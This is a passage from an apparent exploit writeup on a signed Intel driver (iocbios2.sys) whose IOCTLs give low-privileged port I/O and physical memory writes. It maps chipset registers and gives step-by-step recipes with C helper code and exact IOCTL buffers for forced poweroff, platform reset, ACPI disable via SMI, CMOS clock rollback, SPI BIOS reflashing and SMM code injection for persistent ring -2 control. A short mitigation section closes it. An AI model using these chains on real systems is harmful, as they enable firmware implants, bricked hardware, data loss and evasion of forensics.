- Flash descriptor: 4 KiB at offset 0, signature `0x0FF0A55A` at FLVALSIG (descriptor offset 0x10); FLMAP0 region base; descriptor FRBA. Regions: descriptor, BIOS, ME, GbE, Platform Data. Boot Guard (if fused) hashes/verifies BIOS ACM; ME region protected separately by ME/HMRFPO and descriptor master permissions.

Chain A — reflash BIOS (steps):
1. Read/write PCI config to set BCR/BIOS_CNTL bit0 (WPD/BIOSWE) at offset `0xDC` (byte write to `0xCDCFC`-style address via CF8/CFC, or via ECAM physical write). If older BIOS_CNTL has BLE=1 and SMM_BWP=1, also clear BLE (bit1) / SMM_BWP (bit5) if writable, or use SMI 0xB2 handler (3.3).
2. Determine SPIBAR from PCI config `0x10` and FLOCKDN from HSFSTS_CTL (`0x04`). If FLOCKDN=0 and PRx protects BIOS, clear PRx WPE/RPE by writing PR registers. If FLOCKDN=1, PRx/FREG fixed; proceed only if the target region is not protected (Linux's `intel_spi` does the same).
3. Use `0x248C+0x201C` to write SPI registers at physical SPIBAR addresses:
   - read/modify HSFSTS_CTL: clear FSMIE(31), set FDBC=(len-1)<<24, FCYCLE; set W1C bits FCERR(1), AEL(2), FDONE(0); set FGO(16) — then poll SCIP(5) until clear and check FCERR/AEL.
   - Erase sectors: FCYCLE=0x03<<17 (4K) or 0x04<<17 (64K) with FADDR; write: FCYCLE=0x02<<17 with FADDR and FDATA; read: FCYCLE=0x00 with FADDR then read FDATA via `0x248C+0x2018`.
   - For 4-byte/0x06 WREN: hardware sequencer normally handles WREN; if using SW sequencer, write OPMENU0 with opcode 0x06, PREOP/OPTYPE, and SSFSTS_CTL SCGO. (Linux `generic_mem_ops` supplies the exact replacement ops; simplified here.)
4. Payload choice: if Boot Guard not enforced, patch the BIOS region with a UEFI DXE driver or Boot Manager hook; if Boot Guard enforced, modification must preserve signature or patch an unprotected region. GbE region (Intel GbE NIC firmware on desktop chipsets) is often unprotected; ME region writes are gated by ME/descriptor. Persistent across OS reinstall; re-flashing OS does not remove it.
- **Status:** register offsets and flags verified from Linux source; not dynamically exercised on real PCH (QEMU pc has no PCH SPI; QEMU `-M q35` could emulate ICH9 SPI but not run here). Label as hardware-dependent.
- **Mitigation:** BIOS should set BLE+SMM_BWP (only SMM can set BIOSWE), set FLOCKDN and PR ranges covering BIOS, lock descriptor, Boot Guard verified boot; set device ACL/admin gate.

### 3.3 ACPI SMI command port (`0xB2`) and SMM
- Port `0xB2` = APM_CNT (SMI command register); `0xB3` = APM_STS. Writing a byte to `0xB2` asserts SMI# to the CPU (PCH/ICH); the byte is latched and read by the firmware SMI handler (APM_CNT). OS/ACPI uses SMI_CMD port from FADT (commonly `0xB2`); standard values written by OSPM: `0xA0` ACPI_ENABLE, `0xA1` ACPI_DISABLE.
- **SMI enable path (also reachable by port OUT):** SMI generation is gated by `SMI_EN` at **PMBASE+0x30** (32-bit; byte writes to PMBASE+0x30..0x33). Bits (coreboot `bd82x6x/pch.h`): bit0 `GBL_SMI_EN` (global SMI enable), bit4 `SLP_SMI_EN` (write to SLP_EN in PM1_CNT asserts SMI# → SMM intercepts sleep), bit5 `APMC_EN` (writes to APM_CNT 0xB2 cause SMI#), bit11 `MCSMI_EN`, bit13 `TCO_EN`, bit14 `PERIODIC_EN`. An attacker can set APMC_EN|GBL_SMI_EN with a byte write to PMBASE+0x30 (value 0x21) if firmware cleared them, then write 0xB2. Conversely, clearing GBL_SMI_EN (bit0) can block SMI delivery globally — a possible way to defeat BLE-based BIOS lock enforcement (if SMM_BWP=0, the SMM handler that should clear BIOSWE never runs; hypothesis, needs hardware validation).
- Host firmware SMI handlers dispatch on command byte and are not part of the OS. Vulnerabilities/abuses:
  1. **ACPI teardown:** write `0xA1` while Windows is running → SMM clears `SCI_EN` in PM1_CNT; Windows stops receiving ACPI SCI events (power button, thermal, battery) → DoS/hang or missed thermal protection.
  2. **Firmware maintenance commands:** many firmwares expose vendor SMI commands for BIOS flash write enable, BIOS lock/variable lock, TPM clear, S3 resume, ME operations. A command byte that re-enables BIOSWE/lifts SPI protection defeats Chain A's protection; discovering the command requires DSDT/SMI-handler reverse engineering (or brute-force command 0x00..0xFF; unknown commands usually harmless).
  3. **SMI handler exposure:** SMI handler runs ring −2 and often trusts the APM_CNT byte and CPU save-state register values. Our SMI is triggered inside the driver DPC: save state registers are mostly fixed driver values plus AL=command/DX=0xB2; less attacker control than calling OUT from a controlled context, but any handler bug reachable with command byte alone becomes low-priv reachable.
  4. **SMI storm/DoS:** writing 0xB2 in a tight loop can livelock if the handler is slow or does not clear an SMI source; the driver's wait has no timeout.
- QEMU proof: write to 0xB2 traced (`apm_io_write write addr=0x0 val=0xa0/0x01`). Actual SMM execution depends on `smm=on`/SeaBIOS SMM.

### 3.4 SMM/SMRAM injection chain (ring −2)
- i440FX/PIIX SMRAM control register is PCI `00:00.0` offset `0x72` (QEMU `I440FX_SMRAM=0x72`; bits per QEMU `pam.h` and Intel PIIX): `D_OPEN` bit6, `D_CLS` bit5, `D_LCK` bit4, `G_SMRAME` bit3, `C_BASE_SEG` bits3:0 (hardwired 0x2). QEMU sets default 0x02 and `i440fx_write_config` does not implement D_LOCK. Exposing the legacy 0xA0000–0xBFFFF SMRAM to normal CPU requires `D_OPEN|G_SMRAME|2 = 0x4A` (QEMU memory mapping: `smram_region` disabled when D_OPEN; `smram` enabled when G_SMRAME).
- Other Intel generations: coreboot headers show the MCH `SMRAM` control register at `00:00.0` offset `0x9D` with ESMRAMC at `0x9E` on i945/GM45 (same D_OPEN/D_CLS/D_LCK/G_SMRAME layout); Sandy Bridge/Ivy Bridge/Haswell and later use TSEG (TSEGMB/TSEG registers) and the SMRAM relocation path; on modern PCH much of SMM control moved into the PCH/CPU. Exact offset/TSEG layout is platform-specific — verify on target.
- Chain B:
  1. PCI-config byte write `00:00.0 0x72` ← `OLD | 0x40 | 0x08` (0x4A) or set D_OPEN only if G_SMRAME already set. (With CF8/CFC byte OUT directly, or ECAM physical write via `0x248C+0x201C`.)
  2. Use `0x248C+0x201C` to write shellcode into SMRAM (at 0xA0000 for legacy, or TSEG base). Without D_LCK, an attacker can overwrite the SMM handler entry or the SMBASE save-state area (SMBASE default 0x30000, save state at SMBASE+0xFE00..0xFFFF; SMM entry at SMBASE+0x8000). Alternatively open D_OPEN and write SMRAM via normal memory.
  3. Trigger SMI with `0xB2` byte write. CPU enters SMM at SMBASE+0x8000, executes attacker code in ring −2 with full access to SMRAM, chipset config (SMM can modify RCBA/BCR/SPI), and all memory.
  4. Payload: disable BIOS locks / SMM_BWP, set BIOSWE, patch the SMI handler with persistent payload, write kernel `_EPROCESS`/token, then RSM.
- Constraints/likelihood: BIOS normally sets `D_LCK=1` after installing SMM; then D_OPEN is locked until reset and this chain fails. But if D_LCK was left 0 (some firmware, UEFI with SMM disabled), it is a clean ring−2 escalation. Even with D_LCK=1, SMM handler bugs and `0xB2` remain reachable.
- Proved in QEMU: config 0x72 writable; `0x72 ← 0x4A` maps SMRAM at 0xA0000 and it is a separate memory from normal RAM/VGA (wrote/read `0xDEAD` while open, `0xFFFF` closed, SMRAM retained `0xDEAD` after closed write); QEMU D_LOCK unimplemented. Not tested end-to-end SMM code exec on real PCH.

### 3.5 ACPI PM (PM1_CNT / sleep states, SCI_EN)
- ACPI PM I/O block base: from FADT `PM1a_EVT_BLK` / `X_PM1a_EVT_BLK` (or LPC `PMBASE`/`ABASE` config `0x40`). Real PCH: 16-byte-aligned I/O block, varies (coreboot `bd82x6x` uses `DEFAULT_PMBASE 0x500`; other boards 0x400/0x410; read FADT). **QEMU PIIX4 uses 0x600** (PM1a_EVT 0x600, PM1a_CNT 0x604, PM_TMR 0x608). Intel PCH PMBASE+0x30 = SMI_EN, +0x34 = SMI_STS, +0x60.. = TCO block (see 3.8).
- `PM1_CNT` (offset +4, 16 bits): bit0 `SCI_EN`; bits10–12 `SLP_TYPx`; bit13 `SLP_EN`. Writing SLP_EN with a SLP_TYP from DSDT `_S3`/`_S4`/`_S5` triggers the sleep transition; S5 = poweroff.
- Byte-write technique: write low byte `0x01` (keeps SCI_EN set; for a plain S5 you can write 0x00) to `PM1BASE+4`, then high byte `0x20 | (SLP_TYP<<2)` to `PM1BASE+5`. For QEMU `_S5` SLP_TYP=0 → high byte 0x20. Two separate IOCTLs → brief window after low-byte write where SCI_EN (bit0) is cleared if you write 0; use 0x01 for non-S5.
- Impact:
  - **S5:** instant poweroff with no OS flush/shutdown; data loss/anti-forensics; available to any caller who can trigger the gate.
  - **S3/S4:** sleep/hibernate without OS prepare; S4 without saving state can lose hibernation file state; S3 wakes via wake sources; repeated S3 can be DoS.
  - **SCI_EN kill:** write low byte 0x00 with high byte 0x00 (no SLP_EN) clears SCI_EN → OS ACPI event interrupts stop; thermal/battery event handling stalls.
- QEMU proof: byte writes at 0x604/0x605 powered off QEMU in 0.25 s; word write also. Base 0x400/0x1800 did nothing (confirms QEMU base 0x600).
- **SMM sleep intercept:** on Intel PCH, `SMI_EN` `SLP_SMI_EN` (bit4, PMBASE+0x30) makes a write of `SLP_EN` in PM1_CNT assert SMI# instead of entering sleep directly; the firmware SMM sleep handler reads the 3-bit `SLP_TYP` and executes the transition. A byte OUT can thus submit arbitrary `SLP_TYP` values 0–7 to the SMM handler (potential SMM handler indexing bug / out-of-bounds table lookup vector; and if the handler expects OS-prepared state, mismatch → hang/crash). Also set/clear `SLP_SMI_EN` via port OUT to steer whether sleep goes through SMM. Speculative but a concrete new SMM reachability angle.

### 3.6 Reset / fast-init ports
- `0xCF9` Reset Control (Intel PCH): Linux `arch/x86/kernel/reboot.c` performs `outb(2)` ("Request hard reset", bit1 SYS_RST), 50 µs delay, then `outb(0x06)` for warm reset (bit1|bit2 RST_CPU) or `outb(0x0E)` for cold reset (bit1|bit2|bit3 FULL_RST). QEMU i440FX resets on 0x04/0x06/0x0E (0x02 alone ignored; QEMU requires bit2). With our primitive do **two** byte OUTs: `0xCF9 ← 0x02`, then `0xCF9 ← 0x06` (warm) or `0x0E` (cold); the DPC round-trip supplies plenty of delay. A single `0x2484`/`0x2488` byte OUT; no gate beyond privilege. System resets before driver/OS cleanup. Combination: change boot order / write NVRAM first, then reset. Could also act as a hardware kill-switch on detections.
- i8042 keyboard controller `0x64 ← 0xFE`: pulse output-port reset line → CPU/platform reset (QEMU proven 0.21 s; Linux `BOOT_KBD` fallback uses the same). Also `0x64 ← 0xD1` then `0x60 ← outport` (some implementations use data port `0x62` for the same register): bits of i8042 output port (P2): bit0 system reset, bit1 A20 gate, bit2 (mouse), etc.; can toggle A20 or assert reset; may confuse keyboard driver. `0x64 ← 0xAD` disables keyboard; `0x64 ← 0xA7` disables mouse; `0x60` is the keyboard data port. On many laptops `0x62` doubles as ACPI EC data port (see 3.10).
- `0x92` Fast A20/INIT: bit0 A20 gate; bit1 INIT# (fast CPU reset/re-enter real mode). On real Intel PCH, bit1 causes INIT (warm reset) → DOS/reboot/DoS; disabling A20 can alias bit20 in legacy modes (modern long-mode A20 masking may be ignored). QEMU trace accepted writes, but QEMU i440FX didn't reset on bit1.
- `0x61` port B: PIT channel 2 gate/speaker; speaker beep via `0x43`/`0x42`/`0x61` (audible DoS/covert channel); historically NMI/parity control bits.
- `0x80` POST port: diagnostic/status byte; EC/BIOS may snoop it; low-impact side channel; useful as a non-serial marker/covert signal and to pollute POST logs.
- Reset impact: all of CF9/KBC/port92 are **DoS/anti-forensics** primitives, not privilege escalation by themselves; combine with RTC/CMOS or firmware writes for persistence.

### 3.7 CMOS/RTC (`0x70/0x71`) and NMI
- `0x70` write: bit7 = NMI disable (1 masks NMI to CPU), bits6:0 = CMOS/RTC index. `0x71` data read/write. Index port writes are byte; standard RTC 0x00–0x0D (seconds, alarm, minutes, hours, day-of-week, day, month, year, reg A divider, reg B control, reg C flags, reg D valid).
- Reg B (0x0B) bits: 7 SET (freeze clock updates), 6 PIE, 5 AIE, 4 UIE, 3 SQWE, 2 DM (0=BCD, 1=binary), 1 24h (1=24h), 0 DSE. Century register commonly 0x32.
- Legacy CMOS bytes: 0x0E diagnostic status, 0x0F shutdown status (BIOS warm/cold boot behavior), 0x10 equipment (floppy), 0x14/0x15 base memory, 0x17/0x18 extended memory, 0x2D/0x2E checksum, 0x38+ extended BIOS data.
- Impact/chain:
  - Set RTC time/date (or century) before reboot → Windows/HAL reads RTC at boot; can roll the clock back/forward. Useful for time-dependent trust (expired certificates/drivers without timestamps, license expiry, Kerberos/NTP failures), audit/forensic timestamp manipulation. Whether it enables signature bypass depends on driver timestamping; label as plausible not proven.
  - Toggle Reg B DM/24h so BIOS/Windows misreads RTC at boot (e.g., BCD→binary decode mismatch) → wrong clock/date; possible boot-time anomalies.
  - `SET` bit 7 freezes RTC updates; `0x70` bit7 masks NMI globally (suppress NMI watchdog / NMI handlers).
  - Reg B AIE/PIE + RTC alarm registers: program IRQ8 events (alarm/periodic up to 8192 Hz); with PIC masking/unmasking can generate spurious IRQ8 interrupts → DoS or timing side effects; RTC alarm can wake from sleep (if configured).
  - Invalidating CMOS checksum (0x2D/0x2E) may cause legacy BIOS to reload defaults (disabling secure settings); on modern UEFI most setup variables live in SPI NVRAM, so effect model-specific.
- QEMU proof: `mc146818_rtc_ioport_write [0x38] <- 0x5a` from a real byte OUT; index port writes accepted.
- Caveats: RTC updates once per second; write during UIP or set reg B SET first to avoid partial updates; OS also writes RTC occasionally; NMI bit affects all CPUs through chipset.

### 3.8 TCO watchdog
- TCO I/O base from PCI config offset `0x50` (`TCOBASE`, on the SMBus function / LPC; coreboot places TCO at **PMBASE+0x60**); `TCOCTL` at PCI config offset `0x54` with `TCOCTL_EN` bit8 (Linux i2c-i801.c; enable TCO legacy block if disabled). Registers (Linux iTCO_wdt.c / coreboot pch.h): `+0x00` TCO_RLD (reload/current; write 1 reloads; v1 initial at +0x01; in PMBASE terms 0x60), `+0x02` TCO_DAT_IN, `+0x03` TCO_DAT_OUT, `+0x04` TCO1_STS (TCO_TIMEOUT bit3; W1C; PMBASE+0x64), `+0x06` TCO2_STS (bit1 TCO2_STS_SECOND_TO; PMBASE+0x66), `+0x08` TCO1_CNT (bit11 TCO_TMR_HLT: 0 = timer counts, 1 = halted; bit12 TCO_LOCK; bit8 NMI_NOW; PMBASE+0x68), `+0x0A` TCO2_CNT (NO_REBOOT bit; PMBASE+0x6A), `+0x12` TCOv2_TMR (initial count). TCO_EN is bit13 of SMI_EN (`PMBASE+0x30`). NO_REBOOT bit also in RCBA GCS (bit5 TCO v2) or PMC (bit4 TCO v3) per Linux; if NO_REBOOT=1, timeout generates SMI but no reboot — clear it to allow reset.
- With byte writes: clearing TCO1_CNT bit11 (high byte bit3) starts the countdown; TCO_RLD byte write reloads; timeout generates SMI then reboot (if NO_REBOOT=0). Setting TCOv2_TMR shortens timeout. Attack: enable/shorten watchdog → surprise reset/repeated resets (DoS); or halt watchdog to mask watchdog detections.
- QEMU PIIX4 does not expose Intel TCO by default; static.

### 3.9 SMBus
- PCH SMBus host controller (Linux `i2c-i801.c`): I/O base from SMBus PCI function config `0x20` (SMBBAR, 32-byte aligned; some PCH use a MMIO BAR possible — the I/O base is the normal layout). Registers: `+0x00` HSTS (bit0 HOST_BUSY, bit1 INTR, bit2 DEV_ERR, bit3 BUS_ERR, bit4 FAILED, bit5 SMBALERT_STS, bit6 INUSE_STS, bit7 BYTE_DONE; W1C), `+0x02` HCTL (bit0 INTREN, bit1 KILL, bit5 LAST_BYTE, bit6 START=0x40, bit7 PEC_EN; protocol bits4:2: QUICK 0x00, BYTE 0x04, BYTE_DATA 0x08, WORD_DATA 0x0C, BLOCK_DATA 0x14, I2C_BLOCK_DATA 0x18), `+0x03` HCMD, `+0x04` HSTADD (7-bit address<<1 | R/W), `+0x05` HDAT0, `+0x06` HDAT1, `+0x07` BLKDAT, `+0x08` PEC.
- Host configuration is PCI config offset `0x40` (`SMBHSTCFG`): bit0 HST_EN, bit1 SMB_SMI_EN, bit2 I2C_EN, **bit4 SPD_WD (SPD Write Disable)**. The driver needs only config byte writes (CF8/CFC or ECAM) to clear SPD_WD and set HST_EN, then SMBus I/O ports to issue transactions.
- Concrete SPD write: `cfg_byte(SMBus devfn, 0x40) &= ~0x10`; byte OUT `smba+4 ← 0xA0` (SPD 0x50, write), `smba+3 ← offset`, `smba+5 ← data`, `smba+2 ← 0x48` (BYTE_DATA|START; optionally |0x01 INTREN). Wait for HOST_BUSY via delay/`0x2018` read if needed; then reboot. Targets: DIMM SPD EEPROMs (0x50–0x57), laptop smart-battery/charger (e.g. 0x0B/0x12), thermal sensors, clock generators. Corrupting SPD makes firmware misconfigure DRAM at next boot → boot failure/instability (quasi-persistence); battery/charger registers can alter charging/force discharge. Without a read (IN) the attacker is blind (can delay between writes with IOCTL calls). Platform SMBus base/device map needed; not tested in QEMU (QEMU PIIX4 SMBus differs).

### 3.10 Super I/O (`0x2E/0x2F`, `0x4E/0x4F`) and laptop EC (`0x62/0x66`)
- Super I/O config mode: two writes of `0x87` to index port `0x2E` (or `0x4E`), then index `0x07` = logical device number, index/data pair `0x2E/0x2F` (or `0x4E/0x4F`). Standard registers: `0x30/0x31` device activate/base, `0x60/0x61` base, `0xF0` config select; vendor registers for watchdog (e.g. Nuvoton W836xx LDN 8: `0xF2` WDT config, `0xF3` timeout, `0xF4` counter, `0xF5` …; ITE IT87xx LDN 7: `0x71` WDT control, `0x72` timeout, `0x73` WDT count), GPIO, fan control, serial, floppy.
  - Attack: enable/expire watchdog → reset; reconfigure GPIO/fan (thermal DoS); disable UART/keyboard; change boot device; enter vendor test/JTAG mode. Byte accesses fit perfectly. QEMU default pc has no 0x2E SIO (not tested).
- Laptop EC (ACPI EC) at ports `0x62` (data; overlaps the keyboard data alias on some systems) / `0x66` (command/status) or `0x68`/`0x6C`: EC command protocol: write command to 0x66, then data to 0x62 (e.g. standard ACPI EC commands `0x80` RD_EC, `0x81` WR_EC, `0x82` BE_EC, `0x83` BD_EC, `0x84` QR_EC) or vendor commands. `WR_EC` can modify EC RAM controlling charge thresholds, fan curves, thermal limits, LEDs, hotkeys; some ECs allow firmware update mode via commands. Could force overheat/shutdown (DoS), alter battery behavior, or persist EC settings; wrong EC command could hang EC/keyboard. Platform-specific; unproven.
- Precondition: PC firmware may gate SIO config mode via "SIO lock"; EC IBF/OBF polling requires IN reads (driver has none), but attacker can issue writes blind with delays (multiple IOCTLs), or use OS EC driver/polling.

### 3.11 PIC / PIT / DMA / others
- **PIC 8259:** master `0x20` (cmd)/`0x21` (data), slave `0xA0`/`0xA1`. Byte OUT can `EOI` (0x20), mask all (`0x21←0xFF`, `0xA1←0xFF`), or run ICW1–ICW4 sequence (`0x11` to 0x20/0xA0; ICW2 vector base to 0x21/0xA1; ICW3 cascade; ICW4). Remapping vector base in APIC-mode Windows can cause spurious interrupts to vectors with different handlers → crash; also narrow primary/secondary masks. PIRQ routing (3.1) lets an IRQ be routed to the wrong line. QEMU trace proves write path.
- **PIT 8254:** `0x40–0x42` channel counts, `0x43` mode/command; channel 2 + port `0x61` bits0–2 (gate/speaker) generate tones. Reprogramming channel 0/2 rates could perturb timing/beep; not high impact.
- **DMA 8237:** 8-bit channels at `0x00–0x0F` with page regs `0x80–0x8F`; 16-bit channels at `0xC0–0xDF` (page 0x88–0x8F mapping: ch0 page 0x87, ch1 0x83, ch2 0x81, ch3 0x82; ch4 0x8F, ch5 0x8B, ch6 0x89, ch7 0x8A). Registers: base address ch n at `2n`, count at `2n+1`; command `0x08`, status/request `0x09` (bit2 software request?), mask `0x0A`, mode `0x0B`, clear flip-flop `0x0C`, master clear `0x0D`, clear mask `0x0E`, write mask `0x0F`.
  - Potential: channel 0 memory-to-memory mode (command bit0) with channel 0 source and channel 1 destination can copy up to 64 KiB anywhere in low 16 MB without CPU/MMU involvement — an alternate physical memory copy/write primitive; or with a device (floppy FDC on channel 2) program DMA to overwrite memory. No IN → blind; status via no reads. Requires 8237 support (modern PCH still includes ISA DMA for legacy). Not tested in QEMU here; speculative.
- **`0xE9`**: QEMU isa-debugcon; host-visible log; proven driver writes `R`/`W` (prior evidence) and bare-metal here.
- **`0x510`/`0x511`** fw_cfg: selector is 16-bit at 0x510; QEMU ignores byte writes to 0x510 → cannot select fw_cfg entries with byte-only OUT. `0x511` data port is byte, but only affects the currently selected entry (writable fw_cfg files: e.g. `etc/smi/requested-features`, `etc/boot-fail-wait`); DMA interface at 0x514 requires an 8-byte register write. QEMU-only; low value.
- **HPET (`0xFED00000`), LAPIC (`0xFEE00000`), IOAPIC (`0xFEC00000`)** are memory-mapped, not I/O ports; port OUT cannot reach them (other driver primitives `0x2460/0x2464/0x201C` handle them).
- **Intel ME:** no legacy I/O port window; ME firmware lives in SPI flash (reachable through SPI controller/BCR/descriptor as in 3.2) and the HECI/MEI interface is PCI MMIO. Port I/O's contribution to ME attacks is limited to unlocking/triggering SPI writes (and SMI commands). ME region is additionally protected by ME firmware/descriptor (`FLMSTR` master permissions, HMRFPO/host reset); may need ME cooperation to reflash. Unproven.

---

## 4. Step-by-step exploit recipes

All recipes use the same helper (see `porttest.c`):
```c
static BOOL port_out(HANDLE h, WORD ioctl, WORD port, BYTE val) {
    unsigned char in[23]; DWORD ret;
    memset(in, 0, sizeof(in));
    in[4] = port & 0xff; in[5] = port >> 8; in[6] = val;
    return DeviceIoControl(h, ioctl, in, 23, (void*)in, (ioctl==0x89FF2484)?8:4, &ret, NULL);
}
```
Preconditions when the gate matters: enable `SeAuditPrivilege` or `SeSystemEnvironmentPrivilege` in the process token; open `\\.\iocbios2` (device DACL allows standard users per broker relay); iocbios2.sys loaded (signed Intel driver).

Exact byte examples (METHOD_BUFFERED):
```
; reset via CF9 with 0x2488
in[23] = 00 00 00 00 F9 0C 06 00  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
DeviceIoControl(h, 0x89FF2488, in, 23, out, 4, &ret, NULL)
;   -> out[0..3] = 06 00 00 00 (command dword echo), ret = 4
; same via 0x2484
DeviceIoControl(h, 0x89FF2484, in, 23, out, 8, &ret, NULL)
;   -> out[0..7] = 06 00 00 00 00 00 00 00, ret = 8
```
SMI via 0x2018 secondary path (requires cached physical address set with 0x248C first; size e.g. 8):
```
in[15] = 08 00 00 00 B2 7F <8 bytes data>   ; size=8, port=0xB2, value=0x7F
DeviceIoControl(h, 0x89FF2018, in, 15, out, 8, &ret, NULL)  ; also maps/memcpy's cached PA
```

### 4.1 ACPI S5 immediate poweroff (10 byte writes max, no state knowledge)
1. Determine PMBASE: read FADT (`PM1a_CNT_BLK`) via ACPI tables (read RSDP via `0x248C+0x2018` physical read of 0xE0000–0xFFFFF) or simply try the common PCH bases `0x400, 0x410, ..., 0x4F0` (16-byte aligned); QEMU base is `0x600`.
2. For each candidate `B`: `port_out(h, 0x89FF2488, B+4, 0x01)` (keep SCI_EN), `port_out(h, 0x89FF2488, B+5, 0x20 | (s5_typ<<2))`.
   - `s5_typ` from DSDT `^S5` package (often 0; on some Intel boards 5). If unknown, try 0..7; wrong SLP_TYP may enter a different sleep state; SLP_EN triggers transition regardless.
3. System powers off within milliseconds (QEMU proven: 0.25 s bare-metal; OS never flushes).

### 4.2 Hard reset (1 IOCTL)
`port_out(h, 0x89FF2488, 0xCF9, 0x06)` → platform reset. Fallback if CF9 ignored: `port_out(h, 0x89FF2488, 0x64, 0xFE)` (i8042 pulse reset). On real Intel, also `0xCF9 ← 0x0E` (full) or `0x04` (CPU). QEMU proven both.

### 4.3 SMI command / ACPI teardown (one byte)
`port_out(h, 0x89FF2488, 0xB2, 0xA1)` → ACPI_DISABLE via SMM; or vendor SMI command. (`0xA0` = ACPI_ENABLE.) `0xB2` is FADT SMI_CMD port. If firmware's SMI handler re-enables BIOS writes on a command, use that before Chain 4.5. Observe effects by reading PM1_CNT via `0x248C+0x2018`/PortHelper.

### 4.4 RTC/CMOS time rollback + NMI mask (byte pairs)
To set the year to 2020, century 20, 24h BCD (common CMOS layout):
```
port_out(h, 0x89FF2488, 0x70, 0x0B); port_out(h, 0x89FF2488, 0x71, inb_regB | 0x80); // SET=1 freeze
port_out(h, 0x89FF2488, 0x70, 0x09); port_out(h, 0x89FF2488, 0x71, 0x20);          // year = 0x20 (BCD)
port_out(h, 0x89FF2488, 0x70, 0x32); port_out(h, 0x89FF2488, 0x71, 0x20);          // century = 0x20
port_out(h, 0x89FF2488, 0x70, 0x0B); port_out(h, 0x89FF2488, 0x71, inb_regB & ~0x80);// resume
```
(Read regB first with a port-read oracle or use known default 0x02/0x06; alternatively just set SET bit then clear it.) `port_out(...,0x70,0x80|idx)` masks NMI while leaving index unchanged; `port_out(...,0x70,0x00)` unmasks. Reboot → Windows HAL reads RTC → time is 2020 (if no network sync). QEMU trace proves the writes; readback should be done with a test helper.

### 4.5 Firmware flash chain (pseudocode; hardware-dependent)
```
1. CF8/CFC byte config write (if CF8 byte lanes work) or ECAM phys write via 0x248C+0x201C:
   cfg_write_byte(0, 0x1F, 0, 0xDC, cfg_read_byte(0,0x1F,0,0xDC) | 0x01)  // WPD / BIOSWE
2. spibar = cfg_read_dword(devfn(SPI), 0x10) & ~0xFFF;
3. Use 0x248C set cached phys and 0x201C to write at spibar:
   hsfsts = phys_read32(spibar+0x04);
   if (!(hsfsts & FLOCKDN)) clear PRx WPE/RPE (spibar+0x74/0x84) as needed;
   // erase+write 64B blocks:
   phys_write32(spibar+0x08, flash_off);                  // FADDR
   load 64 bytes into spibar+0x10..0x4C;                  // FDATA0..15
   ctl = (count-1)<<24 | (0x02<<17) | (1<<16) | (1<<2)|(1<<1)|(1<<0); // FDBC, WRITE, FGO, W1C
   phys_write32(spibar+0x04, ctl);
   poll phys_read32(spibar+0x04) SCIP(1<<5)==0; check FCERR/AEL.
   // erase 4K: FCYCLE=0x03<<17 at FADDR; WREN via HW sequencer/SW OPMENU (opcode 0x06).
```
Note: `0x248C` takes only a 4-byte physical address and maps 0xC00 bytes; SPIBAR is within 4 GB physical; `0x201C` writes up to 0xC00 bytes at that address (and can overflow beyond map if larger). Read physical via `0x248C+0x2018` (write-then-read `size` bytes). Boot Guard/PRx may still require signed image.

### 4.6 SMM ring −2 chain (pseudocode)
```
1. cfg_write_byte(bus0, dev0, fn0, 0x72, 0x4A)  // D_OPEN|G_SMRAME|C_BASE_SEG (i440FX; 0x40 only if G_SMRAME already set)
2. 0x248C set_phys(0xA0000); 0x201C write payload into SMRAM (SMBASE+0x8000 entry or handler hook)
3. port_out(0x2488, 0xB2, cmd)                   // SMI -> SMM runs attacker payload at ring -2
4. payload disables BLE/SMM_BWP, sets BIOSWE, patches SMI handler for persistence, optionally patches kernel.
```
If `D_LCK` is set (common on real BIOS), opening SMRAM fails until reset; test `SMRAMC` value via config read first.

---

## 5. Risks, assumptions, Windows-version specifics, mitigations

**Assumptions**
- iocbios2.sys loaded with its default device object accessible as `\\.\iocbios2`; the PoC gates on SeAuditPrivilege/SeSystemEnvironmentPrivilege, so a "low-priv" user needs one of those privileges (existing weakness; often grantable to service accounts / via `SeSystemEnvironmentPrivilege`). If the caller has Admin, everything is easy.
- QEMU tests use TCG i440FX (`-machine pc`); real target is an Acer laptop with Intel PCH (likely 100–600 series). PCH register offsets varied slightly across generations; SPIBAR/BCR/SMRAMC/TCO/SMBus addresses must be read on target.
- Physical write/read via `0x248C/0x2018/0x201C` is already established by the package (and alternative agents); port chains reuse it. SPIBAR/TSEG addresses are MMIO and may not be in the 0xC00 map at a 4-byte address? SPIBAR is below 4 GB; `0x248C` stores a dword address so yes (e.g. 0xFE000000 fits). `MmMapIoSpace` of 0xC00 covers the ≤0x100 registers.
- No OS/hypervisor interposition: on modern Windows, port I/O is only possible via driver; that is the point. HVCI does not restrict the driver's DPC `out`. I/O port access policy on Windows 11 (e.g., "Block device installation") irrelevant.

**Risks / side effects**
- Byte-width sequences are non-atomic; between two IOCTLs the OS/firmware can interleave port access (e.g., Windows writes RTC; EC reads i8042). For PM1_CNT low-byte write pending SLP_EN, a transient value is visible to ACPI; avoid clearing SCI_EN (write 0x01 low byte).
- Writing unknown ports can hang the DPC (`KeWaitForSingleObject` unlimited) or reset/power off the machine; broad probing (e.g., 0x400–0x4FF for PMBASE) can disturb devices. Use known bases.
- Reset/poweroff/SMI can happen while OS holds locks → filesystem corruption; treat as DoS/forensic risk.
- SMM/SPI changes can brick/secure-boot-fail the laptop; Boot Guard may reject modified firmware.
- CMOS writes: RTC update cycle race; set SET bit or retry.

**Windows-version specifics**
- Driver binary is the same supplied version 6.5.4.1; the dispatch/length/gate logic and DPC are version-independent. `_IO_STACK_LOCATION` layout same across Win7–Win11 x64 (offsets confirmed in current DDK).
- SeAuditPrivilege/SeSystemEnvironmentPrivilege semantics stable. `\Device\iocbios2` DACL open (per broker relay) — likely default device ACL denies only if hardended. In WinPE (SYSTEM) gate passes. 
- Windows ACPI PMBASE discovery via FADT works on all; Windows itself uses the same.
- Modern Windows uses APIC/HPET, so PIC/PIT writes mostly do not affect the running system (good for safety, lowers PIC impact); legacy ports still exist in PCH.
- Windows 11/VBS/HVCI do not block DPC port I/O or SMM; DMA/IOMMU affect DMA attacks not port OUT.

**Mitigation (defender)**
- Restrict driver access: tighten device DACL to admin/required users; require Admin or stronger privilege than SeAudit in dispatch; or remove the driver.
- Whitelist permitted ports and enforce fixed width/values; validate the 23-byte input structure; bound OutputBufferLength; fill output buffer (`RtlZeroMemory`) to kill stale-tail leak; fix `Information` to actual written bytes.
- Protect firmware: set BIOS lock (BLE/SMM_BWP), FLOCKDN, PRx covering BIOS, Boot Guard; set SMRAM D_LCK=1; lock TCO/NO_REBOOT as appropriate; set descriptor master permissions.
- ACPI: nothing prevents OS-level PM1_CNT writes from an admin; only restrict driver gate.
